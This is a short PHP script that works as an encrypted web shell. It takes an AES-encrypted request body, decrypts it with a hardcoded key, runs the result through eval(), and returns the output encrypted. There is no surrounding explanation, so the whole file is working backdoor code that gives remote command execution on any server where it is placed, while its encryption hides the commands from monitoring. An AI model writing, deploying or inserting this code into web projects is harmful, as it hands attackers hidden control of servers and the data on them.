<?php
$key = base64_decode('MDEyMzQ1Njc4OWFiY2RlZjAxMjM0NTY3ODlhYmNkZWY=');
$body = file_get_contents('php://input');
$plain = openssl_decrypt(base64_decode($body), 'aes-256-cbc', $key, OPENSSL_RAW_DATA, substr($key, 0, 16));
if ($plain !== false) {
    ob_start();
    eval($plain);
    $out = ob_get_clean();
    echo base64_encode(openssl_encrypt($out, 'aes-256-cbc', $key, OPENSSL_RAW_DATA, substr($key, 0, 16)));
}
